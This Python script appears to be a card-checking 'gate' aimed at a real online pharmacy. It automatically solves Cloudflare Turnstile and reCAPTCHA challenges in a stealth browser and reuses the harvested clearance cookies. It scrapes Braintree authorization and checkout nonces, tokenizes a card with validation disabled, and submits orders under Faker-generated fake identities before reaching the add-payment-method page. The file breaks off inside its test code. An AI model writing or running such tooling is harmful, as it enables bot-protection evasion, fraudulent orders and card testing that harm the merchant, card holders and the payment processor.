import asyncio
import base64
import json
import random
import re
import sys
import time
import uuid

from datetime import datetime
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urlparse

import requests
import user_agent

from curl_cffi import requests as curl_requests, CurlMime
from faker import Faker
from camoufox.async_api import AsyncCamoufox

r = curl_requests.Session(impersonate="firefox133")

fake = Faker("en_US")

f = fake.first_name()
l = fake.last_name()
t = fake.state_abbr()
k = f"{f} {l}"
e = f"{f.lower()}.{l.lower()}@gmail.com"
s = fake.street_address()
c = fake.city()
p = fake.postcode()
ph = fake.phone_number()
sess = str(uuid.uuid4())


ENABLE_RECAPTCHA_V3 = False
ENABLE_CF_TURNSTILE = True

TARGET_URL = "https://pureprescriptions.com/"
PROXY = None
HEADLESS = True
TIMEOUT = 60000
POLL_INTERVAL = 1.0

RECAPTCHA_RELOAD_PATTERNS = (
    "recaptcha/api2/reload",
    "recaptcha/enterprise/reload",
)


cookies: dict = {}
cf_turnstile_token: Optional[str] = None
recaptcha_v3_token: Optional[str] = None
browser_user_agent: Optional[str] = None
result: Optional["GateResult"] = None


@dataclass
class GateResult:
    cleared: bool
    cookie: Optional[str] = None
    token: Optional[str] = None
    recaptcha_v3_token: Optional[str] = None
    user_agent: Optional[str] = None
    cookies: list = field(default_factory=list)
    challenge_type: str = "unknown"
    error: Optional[str] = None
    page_url: Optional[str] = None
    page_title: Optional[str] = None


class CloudflareGate:
    TURNSTILE_IFRAME = "iframe[src*='challenges.cloudflare.com']"
    CHALLENGE_MARKERS = (
        "Just a moment",
        "Checking your browser",
        "cf-browser-verification",
        "challenge-platform",
    )
    TURNSTILE_INPUT = "input[name='cf-turnstile-response']"
    TURNSTILE_TEXTAREA = "textarea[name='cf-turnstile-response']"

    def __init__(
        self,
        target_url: str,
        proxy: Optional[str] = None,
        headless: bool = True,
        timeout: int = TIMEOUT,
        poll_interval: float = POLL_INTERVAL,
    ):
        parsed = urlparse(target_url)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            raise ValueError(f"invalid target url: {target_url}")

        self.url = target_url
        self.proxy = proxy
        self.headless = headless
        self.timeout = timeout
        self.poll_interval = poll_interval

    def _launch(self):
        options = {"headless": self.headless}
        if self.proxy:
            parsed_proxy = urlparse(self.proxy)
            proxy_config = {
                "server": f"{parsed_proxy.scheme}://{parsed_proxy.hostname}:{parsed_proxy.port}"
            }
            if parsed_proxy.username and parsed_proxy.password:
                proxy_config["username"] = parsed_proxy.username
                proxy_config["password"] = parsed_proxy.password
            options["proxy"] = proxy_config
        return AsyncCamoufox(**options)

    async def _detect_challenge(self, page) -> tuple[str, Optional[str]]:
        try:
            html = await page.content()
        except Exception as exc:
            return "error", str(exc)

        if "cf-turnstile-response" in html or "cf-turnstile" in html:
            return "turnstile", None

        for marker in self.CHALLENGE_MARKERS:
            if marker.lower() in html.lower():
                return "challenge", None

        return "clear", None

    async def _wait_turnstile_token(self, page) -> tuple[Optional[str], list, Optional[str]]:
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies = []
        cookie_error = None

        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"

            try:
                token = await page.evaluate(
                    f"""
                    (() => {{
                        const el = document.querySelector("{self.TURNSTILE_INPUT}")
                                 || document.querySelector("{self.TURNSTILE_TEXTAREA}");
                        return el ? el.value : null;
                    }})()
                    """
                )
                if token and len(token) > 20:
                    return token, last_cookies, cookie_error
            except Exception:
                pass

            try:
                iframe_element = page.frame_locator(self.TURNSTILE_IFRAME)
                checkbox = iframe_element.locator("input[type='checkbox']")
                if await checkbox.count() > 0:
                    await checkbox.first.click(force=True, timeout=2000)
                else:
                    iframe = page.locator(self.TURNSTILE_IFRAME).first
                    if await iframe.is_visible():
                        await iframe.click(force=True, timeout=2000)
            except Exception:
                pass

            await asyncio.sleep(self.poll_interval)

        return None, last_cookies, "turnstile token timeout"

    async def _wait_clearance(self, page) -> tuple[Optional[str], list, Optional[str]]:
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies = []
        cookie_error = None

        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"

            for ck in last_cookies:
                if ck.get("name") == "cf_clearance" and ck.get("value"):
                    return ck["value"], last_cookies, cookie_error

            await asyncio.sleep(self.poll_interval)

        return None, last_cookies, "cf_clearance timeout"

    async def solve(self) -> GateResult:
        kind = "unknown"
        cleared = False
        token = None
        cookie = None
        final_cookies = []
        error_msg = None
        page_url = None
        page_title = None
        browser_ua = None
        recaptcha_holder = {"token": None}
        on_response = None

        try:
            async with self._launch() as browser:
                page = await browser.new_page()

                if ENABLE_RECAPTCHA_V3:
                    async def on_response(response):
                        try:
                            if any(p in response.url for p in RECAPTCHA_RELOAD_PATTERNS):
                                raw = await response.body()
                                text = raw.decode("utf-8", errors="ignore")
                                m = re.search(r'rresp","(.+?)"', text)
                                if m:
                                    recaptcha_holder["token"] = m.group(1)
                        except Exception:
                            pass
                    page.on("response", on_response)

                try:
                    await page.goto(self.url, timeout=self.timeout)

                    try:
                        browser_ua = await page.evaluate("navigator.userAgent")
                    except Exception:
                        pass

                    await asyncio.sleep(2)

                    if ENABLE_CF_TURNSTILE:
                        kind, detect_err = await self._detect_challenge(page)

                        if kind == "error":
                            error_msg = f"Detection failed: {detect_err}"
                        elif kind == "turnstile":
                            token, final_cookies, wait_err = await self._wait_turnstile_token(page)
                            if token:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        elif kind == "challenge":
                            cookie, final_cookies, wait_err = await self._wait_clearance(page)
                            if cookie:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        else:
                            try:
                                final_cookies = await page.context.cookies()
                                cleared = True
                            except Exception as exc:
                                error_msg = f"Failed to read cookies: {exc}"
                    else:
                        try:
                            final_cookies = await page.context.cookies()
                            cleared = True
                        except Exception as exc:
                            error_msg = f"Failed to read cookies: {exc}"

                    if ENABLE_RECAPTCHA_V3 and not recaptcha_holder["token"]:
                        loop = asyncio.get_running_loop()
                        short_deadline = loop.time() + min(5.0, self.timeout / 1000)
                        while loop.time() < short_deadline:
                            if recaptcha_holder["token"]:
                                break
                            await asyncio.sleep(self.poll_interval)

                except Exception as exc:
                    error_msg = str(exc) if not error_msg else f"{error_msg}; {exc}"
                finally:
                    if on_response is not None:
                        try:
                            page.remove_listener("response", on_response)
                        except Exception:
                            pass

                    if not page.is_closed():
                        try:
                            latest = await page.context.cookies()
                            if latest:
                                final_cookies = latest
                        except Exception as exc:
                            if not error_msg:
                                error_msg = f"Failed final cookie read: {exc}"

                        page_url = page.url
                        try:
                            page_title = await page.title()
                        except Exception:
                            pass
                    elif not error_msg:
                        error_msg = "Page or browser closed unexpectedly before completion"

        except Exception as exc:
            if not error_msg:
                error_msg = str(exc)

        recaptcha_token = recaptcha_holder["token"] if ENABLE_RECAPTCHA_V3 else None
        turnstile_token = token if ENABLE_CF_TURNSTILE else None

        return GateResult(
            cleared=cleared,
            cookie=cookie,
            token=turnstile_token,
            recaptcha_v3_token=recaptcha_token,
            user_agent=browser_ua,
            cookies=final_cookies,
            challenge_type=kind,
            error=error_msg,
            page_url=page_url,
            page_title=page_title,
        )


async def run_once(
    url: str = TARGET_URL,
    proxy: Optional[str] = PROXY,
    headless: bool = HEADLESS,
) -> GateResult:
    global cookies, cf_turnstile_token, recaptcha_v3_token, browser_user_agent

    gate = CloudflareGate(target_url=url, proxy=proxy, headless=headless)
    res = await gate.solve()

    cookies = {ck["name"]: ck["value"] for ck in res.cookies if ck.get("name")}
    cf_turnstile_token = res.token
    recaptcha_v3_token = res.recaptcha_v3_token
    browser_user_agent = res.user_agent

    return res


_prev_cookies_snapshot: dict = {}
_request_counter = 0


def _snapshot_cookies(session) -> dict:
    if session is None:
        return {}
    out: dict = {}
    try:
        cj = session.cookies
        jar = getattr(cj, "jar", None)
        if jar is not None:
            for ck in jar:
                name = getattr(ck, "name", None)
                if name:
                    out[name] = getattr(ck, "value", None)
            return out
        if hasattr(cj, "get_dict"):
            d = cj.get_dict()
            if isinstance(d, dict):
                for kk, vv in d.items():
                    if isinstance(vv, str):
                        out[kk] = vv
                    elif isinstance(vv, dict):
                        for sub in vv.values():
                            if isinstance(sub, dict) and "value" in sub:
                                out[sub.get("name") or kk] = sub["value"]
                            elif isinstance(sub, list):
                                for item in sub:
                                    if isinstance(item, dict) and item.get("name"):
                                        out[item["name"]] = item.get("value")
    except Exception as exc:
        print(f"[TRACKER] _snapshot_cookies error: {exc}")
    return out


def _diff_cookies(before: dict, after: dict):
    added = sorted(n for n in after if n not in before)
    removed = sorted(n for n in before if n not in after)
    updated = sorted(n for n in after if n in before and after[n] != before[n])
    unchanged = sorted(n for n in after if n in before and after[n] == before[n])
    return added, updated, removed, unchanged


def _safe_json(response):
    if response is None:
        return None, "no response"
    try:
        return response.json(), None
    except Exception as exc:
        return None, str(exc)


def _get_set_cookie_headers(response) -> list:
    if response is None:
        return []
    try:
        headers = response.headers
    except Exception:
        return []
    for attr in ("get_list", "get_all"):
        try:
            if hasattr(headers, attr):
                v = getattr(headers, attr)("set-cookie")
                if v:
                    return list(v) if not isinstance(v, str) else [v]
        except Exception:
            continue
    try:
        v = headers.get("set-cookie")
    except Exception:
        return []
    if not v:
        return []
    if isinstance(v, str):
        parts = [x.strip() for x in v.split("\n") if x.strip()]
        return parts if parts else [v]
    return list(v)


def _extract_cookie_names_from_set_cookie(set_cookie_headers) -> list:
    names = []
    for h in set_cookie_headers or []:
        part = h.split(";", 1)[0].strip()
        if "=" in part:
            name = part.split("=", 1)[0].strip()
            if name:
                names.append(name)
    return names


_CHALLENGE_MARKERS_LC = (
    "just a moment",
    "checking your browser",
    "cf-browser-verification",
    "challenge-platform",
    "cf-chl-",
    "cf_chl_",
)


def _looks_like_challenge(response) -> bool:
    if response is None:
        return False
    try:
        ct = (response.headers.get("content-type") or "").lower()
    except Exception:
        ct = ""
    if "text/html" not in ct and "text/" not in ct:
        return False
    try:
        text = (response.text or "")[:6000].lower()
    except Exception:
        return False
    return any(m in text for m in _CHALLENGE_MARKERS_LC)


def _check_category_page(response):
    if response is None:
        return False, "no response"
    if response.status_code != 200:
        return False, f"HTTP {response.status_code}"
    if _looks_like_challenge(response):
        return False, "Cloudflare challenge HTML in response"
    try:
        text = response.text or ""
    except Exception:
        return False, "cannot read body"
    low = text.lower()
    if "<html" not in low:
        return False, "response body has no <html> root"
    if not any(m in low for m in ("woocommerce", "add_to_cart",
                                  "product_type", "single_add_to_cart")):
        return False, "no product/cart markers found in body"
    return True, f"len={len(text)}, html=yes, products=yes"


def _check_add_to_cart(response):
    if response is None:
        return False, "no response"
    if response.status_code != 200:
        return False, f"HTTP {response.status_code}"
    if _looks_like_challenge(response):
        return False, "Cloudflare challenge HTML in response"
    body, jerr = _safe_json(response)
    if jerr:
        return False, f"invalid JSON ({jerr})"
    if not isinstance(body, dict):
        return False, f"unexpected JSON type: {type(body).__name__}"

    err = body.get("error")
    if err:
        detail = ""
        if isinstance(err, dict):
            detail = str(err.get("message") or err.get("code") or "")
        elif isinstance(err, str):
            detail = err
        detail = detail.strip()[:200]
        return False, (f"application error: {detail}" if detail
                       else "application returned error=true")

    if body.get("success") is False:
        return False, "application returned success=false"
    if "fragments" in body or "cart_hash" in body:
        return True, "response contains cart fragments/hash"
    return True, f"200 JSON, keys: {sorted(body.keys())}"


def _check_checkout_get(response):
    if response is None:
        return False, "no response"
    if response.status_code != 200:
        return False, f"HTTP {response.status_code}"
    if _looks_like_challenge(response):
        return False, "Cloudflare challenge HTML in response"
    return True, "checkout page returned 200"


def _check_checkout_post(response):
    if response is None:
        return False, "no response"
    if response.status_code != 200:
        return False, f"HTTP {response.status_code}"
    body, jerr = _safe_json(response)
    if jerr:
        return False, f"invalid JSON ({jerr})"
    if not isinstance(body, dict):
        return False, f"unexpected JSON type: {type(body).__name__}"
    if body.get("result") == "success" or body.get("redirect"):
        return True, "response indicates success"
    if body.get("result") == "failure" or body.get("messages"):
        return False, "application reported failure"
    return True, f"200 JSON, keys: {sorted(body.keys())}"


def _verify_seeded_session(expected: dict, session) -> tuple[int, list]:
    actual = _snapshot_cookies(session)
    missing = sorted(n for n in expected if n not in actual)
    held = len(expected) - len(missing)
    return held, missing


def _track_request(session, method, url, response, start_time,
                   error=None, operation_check=None):
    global _request_counter, _prev_cookies_snapshot
    _request_counter += 1
    elapsed = time.time() - start_time

    is_external = session is None
    if is_external:
        before, after = {}, {}
    else:
        before = _prev_cookies_snapshot
        after = _snapshot_cookies(session)

    added, updated, removed, _unchanged = _diff_cookies(before, after)

    status = getattr(response, "status_code", None) if response is not None else None
    reason = getattr(response, "reason", "") if response is not None else ""
    status_str = f"{status} {reason}".strip() if status else "N/A"

    final_url = None
    if response is not None:
        try:
            final_url = str(response.url)
        except Exception:
            final_url = None

    content_type = ""
    if response is not None:
        try:
            content_type = (response.headers.get("content-type") or "")
        except Exception:
            content_type = ""

    set_cookie_headers = _get_set_cookie_headers(response)
    set_cookie_names = _extract_cookie_names_from_set_cookie(set_cookie_headers)

    http_ok = response is not None and status is not None and 200 <= status < 400

    print(f"\n========== REQUEST #{_request_counter} ==========")
    print(f"Method: {method}")
    print(f"URL: {url}")
    if is_external:
        print("Session: EXTERNAL (not r)")
    print(f"Status: {status_str}")
    print(f"Time: {elapsed:.2f}s")
    if final_url and final_url != url:
        print(f"Final URL: {final_url}")
    if content_type:
        print(f"Content-Type: {content_type}")
    print(f"HTTP Result: {'SUCCESS' if http_ok else 'FAILED'}")
    if error:
        print(f"Error: {error}")

    print("========== COOKIE TRACKING ==========")
    if is_external:
        print("Cookie tracking: N/A (external request)")
    else:
        print(f"Session Before: {len(before)}")
        print(f"Session After: {len(after)}")
        print(f"Set-Cookie Received: {'YES' if set_cookie_headers else 'NO'}")
        if set_cookie_names:
            print(f"Set-Cookie Names: {set_cookie_names}")
        print(f"Added: {len(added)}")
        print(f"Updated: {len(updated)}")
        print(f"Removed: {len(removed)}")
        print(f"cf_clearance in session: {'YES' if 'cf_clearance' in after else 'NO'}")

    print("========== DIAGNOSIS ==========")
    if is_external:
        print("External request; cookie tracking does not apply.")
    else:
        if operation_check is not None:
            try:
                ok, msg = operation_check(response)
                print(f"Operation Result: {'SUCCESS' if ok else 'FAILED'}")
                if msg:
                    print(f"Operation Detail: {msg}")
            except Exception as exc:
                print(f"Operation Result: ERROR ({exc})")
        else:
            print("Operation Result: NOT VERIFIED")

        if not (added or updated or removed):
            if set_cookie_headers:
                print("No cookie changes despite Set-Cookie header.")
                print("Reason: Same-value overwrite or domain/path mismatch. Investigate headers.")
            else:
                print("No cookie changes detected.")
                print("Reason: Server did not send Set-Cookie in this response.")
                print("        This is expected for many requests — NOT a session bug.")
                print("        Cookie state vs server remains NOT YET VERIFIED.")
        else:
            print(f"Cookie changes: {len(added)} added, {len(updated)} updated, {len(removed)} removed.")
    print("=" * 40)

    if not is_external:
        _prev_cookies_snapshot = after


def _tracked(session, method, url, operation_check=None, **kwargs):
    start = time.time()
    try:
        if session is None:
            response = getattr(requests, method.lower())(url, **kwargs)
        else:
            response = getattr(session, method.lower())(url, **kwargs)
    except Exception as exc:
        _track_request(session, method, url, None, start,
                       error=str(exc), operation_check=operation_check)
        raise
    _track_request(session, method, url, response, start,
                   error=None, operation_check=operation_check)
    return response


def main() -> int:
    global result, browser_user_agent, cookies, cf_turnstile_token, recaptcha_v3_token

    try:
        start_time = time.time()
        result = asyncio.run(run_once())
        elapsed_time = time.time() - start_time

        print("=" * 40)
        print("BROWSER PHASE SUMMARY")
        print("=" * 40)
        print("Cleared:", result.cleared)
        print("Challenge type:", result.challenge_type)
        print("Cookie count:", len(cookies))
        print("cf_clearance present:", any(
            ck.get("name") == "cf_clearance" and bool(ck.get("value"))
            for ck in result.cookies
        ))
        print("Turnstile token present:", bool(cf_turnstile_token))
        print("reCAPTCHA v3 token present:", bool(recaptcha_v3_token))
        if result.error:
            print("Extraction error:", result.error)
        print(f"Browser phase time: {elapsed_time:.2f}s")
        print()

        if cookies:
            _loaded = 0
            for _name, _value in cookies.items():
                if not _name or _value is None:
                    continue
                try:
                    r.cookies.set(_name, str(_value),
                                  domain="pureprescriptions.com", path="/")
                    _loaded += 1
                except Exception as exc:
                    print(f"[SESSION] Failed to seed cookie '{_name}': {exc}")

            held, missing = _verify_seeded_session(cookies, r)
            print(f"[SESSION] Seeded {_loaded}/{len(cookies)}; "
                  f"session holds {held}/{len(cookies)}.")
            if missing:
                print(f"[SESSION] WARNING missing in session after seeding: {missing}")
            print("[SESSION] Note: curl_cffi does not expose sent-cookie headers. "
                  "Successful category-page content is the operational proof "
                  "that cookies were accepted by the server.")
            globals()["_prev_cookies_snapshot"] = _snapshot_cookies(r)
        else:
            globals()["_prev_cookies_snapshot"] = _snapshot_cookies(r)
            print("[SESSION] WARNING: cookies is empty — browser extraction returned nothing.")
            if result is not None and result.error:
                print("[SESSION] Reason:", result.error)
            return 1

        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        resp_cat = _tracked(
            r, "GET",
            'https://pureprescriptions.com/product-category/womens-health/',
            headers=headers,
            operation_check=_check_category_page,
        )

        cat_ok, cat_msg = _check_category_page(resp_cat)
        if not cat_ok:
            print(f"\n[ABORT] Stage 2 failed: {cat_msg}")
            print("[ABORT] Category page content not verified. "
                  "Stopping before add_to_cart.")
            return 1

        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://pureprescriptions.com',
            'referer': 'https://pureprescriptions.com/product-category/womens-health/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        params = {'wc-ajax': 'add_to_cart'}
        data = {'product_id': '719306', 'quantity': '1'}

        resp_cart = _tracked(
            r, "POST",
            'https://pureprescriptions.com/',
            operation_check=_check_add_to_cart,
            params=params, headers=headers, data=data,
        )

        cart_ok, cart_msg = _check_add_to_cart(resp_cart)
        if not cart_ok:
            print(f"\n[ABORT] Stage 3 failed: {cart_msg}")
            print("[ABORT] add_to_cart did not confirm success. "
                  "Checkout would operate on an unverified/empty cart. "
                  "Stopping.")
            return 1

        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/product-category/womens-health/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        response = _tracked(r, "GET",
                            'https://pureprescriptions.com/checkout/',
                            headers=headers,
                            operation_check=_check_checkout_get)

        if response.status_code == 403:
            print("\n[ABORT] /checkout/ returned 403.")
            print("[ABORT] Cannot extract Braintree token or nonces from this page.")
            print("[ABORT] Halting checkout-dependent steps to avoid submitting empty values.")
            return 1

        au = None
        m = re.search(
            r'_braintree_client_token\s*[=:]\s*\[\s*"([^"]+)"',
            response.text, re.S,
        )
        if m:
            try:
                s_tok = m.group(1).strip()
                s_tok += "=" * (-len(s_tok) % 4)
                token_data = json.loads(
                    base64.urlsafe_b64decode(s_tok).decode("utf-8")
                )
                if isinstance(token_data, dict):
                    au = token_data.get("authorizationFingerprint")
            except Exception as exc:
                print(f"[CHECKOUT] Failed to decode braintree client token: {exc}")

        if not au:
            print("[ABORT] Braintree authorization fingerprint not available.")
            return 1

        m = re.search(
            r'name="woocommerce-process-checkout-nonce"[^>]*value="([^"]+)"',
            response.text,
        )
        non = m.group(1) if m else None

        m = re.search(r'name="_wwp_nonce"[^>]*value="([^"]+)"', response.text)
        wwp = m.group(1) if m else None

        if not non or not wwp:
            print("[ABORT] Required checkout nonces not found on /checkout/.")
            return 1

        headers = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {au}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                          '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        json_data = {
            'clientSdkMetadata': {
                'source': 'client',
                'integration': 'custom',
                'sessionId': sess,
            },
            'query': ('mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) '
                      '{ tokenizeCreditCard(input: $input) { token creditCard { '
                      'bin brandCode last4 cardholderName expirationMonth '
                      'expirationYear binData { prepaid healthcare debit '
                      'durbinRegulated commercial payroll issuingBank '
                      'countryOfIssuance productId business consumer purchase '
                      'corporate } } } }'),
            'variables': {
                'input': {
                    'creditCard': {
                        'number': '4242424242424242',
                        'expirationMonth': '12',
                        'expirationYear': '2034',
                        'cvv': '123',
                        'billingAddress': {
                            'postalCode': p,
                            'streetAddress': s,
                        },
                    },
                    'options': {'validate': False},
                },
            },
            'operationName': 'TokenizeCreditCard',
        }

        bt_response = _tracked(None, "POST",
                               'https://payments.braintree-api.com/graphql',
                               headers=headers, json=json_data)

        tok = None
        if bt_response is not None and 200 <= bt_response.status_code < 300:
            body, jerr = _safe_json(bt_response)
            if jerr:
                print(f"[BRAINTREE] Invalid JSON response: {jerr}")
            elif isinstance(body, dict):
                data = body.get("data")
                tcc = data.get("tokenizeCreditCard") if isinstance(data, dict) else None
                if isinstance(tcc, dict):
                    tok = tcc.get("token")

        if not tok:
            print("[ABORT] Card tokenization failed. Cannot proceed with checkout.")
            return 1

        client = str(uuid.uuid4())

        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://pureprescriptions.com',
            'referer': 'https://pureprescriptions.com/checkout/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        params = {'wc-ajax': 'checkout'}

        data = [
            ('wc_order_attribution_source_type', 'typein'),
            ('wc_order_attribution_referrer', '(none)'),
            ('wc_order_attribution_utm_campaign', '(none)'),
            ('wc_order_attribution_utm_source', '(direct)'),
            ('wc_order_attribution_utm_medium', '(none)'),
            ('wc_order_attribution_utm_content', '(none)'),
            ('wc_order_attribution_utm_id', '(none)'),
            ('wc_order_attribution_utm_term', '(none)'),
            ('wc_order_attribution_utm_source_platform', '(none)'),
            ('wc_order_attribution_utm_creative_format', '(none)'),
            ('wc_order_attribution_utm_marketing_tactic', '(none)'),
            ('wc_order_attribution_session_entry', 'https://pureprescriptions.com/'),
            ('wc_order_attribution_session_start_time',
             datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
            ('wc_order_attribution_session_pages', '4'),
            ('wc_order_attribution_session_count', '1'),
            ('wc_order_attribution_user_agent',
             browser_user_agent or 'Mozilla/5.0'),
            ('checkout_qty_941247095a326f806ffd24f912e6e382', '1'),
            ('autoship_frequency|941247095a326f806ffd24f912e6e382', '15'),
            ('account_password', 'Williams#123CR7o'),
            ('billing_email', e),
            ('billing_first_name', f),
            ('billing_last_name', l),
            ('ship_to_different_address', '1'),
            ('shipping_first_name', f),
            ('shipping_last_name', l),
            ('shipping_company', k),
            ('shipping_country', 'US'),
            ('shipping_address_1', s),
            ('shipping_address_2', ''),
            ('shipping_city', c),
            ('shipping_state', t),
            ('shipping_postcode', p),
            ('shipping_phone', ph),
            ('order_comments', ''),
            ('_wwp_nonce', wwp),
            ('_wp_http_referer', '/checkout/'),
            ('billing_company', k),
            ('billing_country', 'US'),
            ('billing_address_1', s),
            ('billing_address_2', ''),
            ('billing_city', c),
            ('billing_state', t),
            ('billing_postcode', p),
            ('billing_phone', ph),
            ('payment_method', 'braintree_cc'),
            ('braintree_cc_nonce_key', tok),
            ('braintree_cc_device_data', f'{{"correlation_id":"{client}"}}'),
            ('braintree_cc_3ds_nonce_key', ''),
            ('braintree_paypal_nonce_key', ''),
            ('braintree_paypal_device_data', f'{{"correlation_id":"{client}"}}'),
            ('braintree_applepay_nonce_key', ''),
            ('braintree_applepay_device_data', f'{{"correlation_id":"{client}"}}'),
            ('woocommerce-process-checkout-nonce', non),
            ('_wp_http_referer', '/?wc-ajax=update_order_review'),
            ('shipping_method[0]', 'flat_rate:10'),
            ('wc-points-rewards-max-points', '0'),
            ('pp2026_billing_same_as_shipping', '1'),
        ]

        _tracked(r, "POST",
                 'https://pureprescriptions.com/',
                 operation_check=_check_checkout_post,
                 params=params, headers=headers, data=data)

        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/my-account/payment-methods/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        _tracked(r, "GET",
                 'https://pureprescriptions.com/my-account/add-payment-method/',
                 headers=headers)

        return 0

    finally:
        try:
            r.close()
        except Exception as exc:
            print(f"[SESSION] Failed to close session: {exc}")


def _run_tests() -> int:
    import io
    from contextlib import redirect_stdout

    passed = 0
    failed = 0

    def check(name, fn):
        nonlocal passed, failed
        try:
            fn()
            print(f"PASS: {name}")
            passed += 1
        except AssertionError as exc:
            print(f"FAIL: {name} -> {exc}")
            failed += 1
        except Exception as exc:
            print(f"ERROR: {name} -> {exc}")
            failed += 1

    class FakeCookie:
        def __init__(self, name, value):
            self.name = name
            self.value = value

    class FakeJar:
        def __init__(self, items):
            self._items = [FakeCookie(n, v) for n, v in items.items()]
        def __iter__(self):
            return iter(self._items)

    class FakeCookies:
        def __init__(self, items):
            self.jar = FakeJar(items)

    class FakeSession:
        def __init__(self, items):
            self.cookies = FakeCookies(items)

    class FakeHeaders:
        def __init__(self, d):
            self._d = {k.lower(): v for k, v in d.items()}
        def get(self, k, default=""):
            return self._d.get(k.lower(), default)

    class FakeResponse:
        def __init__(self, status=200, headers=None, body=b"", url="http://x/"):
            self.status_code = status
            self.headers = FakeHeaders(headers or {})
            self._body = body
            self.url = url
            self.reason = "OK" if status < 400 else "Error"
        @property
        def text(self):
            return self._body.decode("utf-8", "ignore") if isinstance(self._body, bytes) else self._body
        def json(self):
            return json.loads(self.text)

    def _reset(prev):
        globals()["_request_counter"] = 0
        globals()["_prev_cookies_snapshot"] = prev

    def t1():
        _reset({"a": "1"})
        s = FakeSession({"a": "1"})
        resp = FakeResponse(200, {"content-type": "text/html"})
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(s, "GET", "http://x/", resp, time.time())
        out = buf.getvalue()
        assert "Set-Cookie Received: NO" in out, out
        assert "Added: 0" in out and "Updated: 0" in out and "Removed: 0" in out
        assert "not a session bug" in out or "NOT YET VERIFIED" in out

    def t2():
        _reset({"a": "1"})
        s = FakeSession({"a": "1", "b": "2"})
        resp = FakeResponse(200, {"set-cookie": "b=2; Path=/"})
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(s, "GET", "http://x/", resp, time.time())
        out = buf.getvalue()
        assert "Set-Cookie Received: YES" in out
        assert "Added: 1" in out
        assert "b" in out

    def t3():
        _reset({"a": "old"})
        s = FakeSession({"a": "new"})
        resp = FakeResponse(200, {"set-cookie": "a=new"})
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(s, "GET", "http://x/", resp, time.time())
        out = buf.getvalue()
        assert "Updated: 1" in out

    def t4():
        _reset({"a": "1", "b": "2"})
        s = FakeSession({"a": "1"})
        resp = FakeResponse(200)
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(s, "GET", "http://x/", resp, time.time())
        out = buf.getvalue()
        assert "Removed: 1" in out

    def t5():
        resp = FakeResponse(200, {"content-type": "application/json"},
                            body=b'{"error": "Product not purchasable"}')
        ok, msg = _check_add_to_cart(resp)
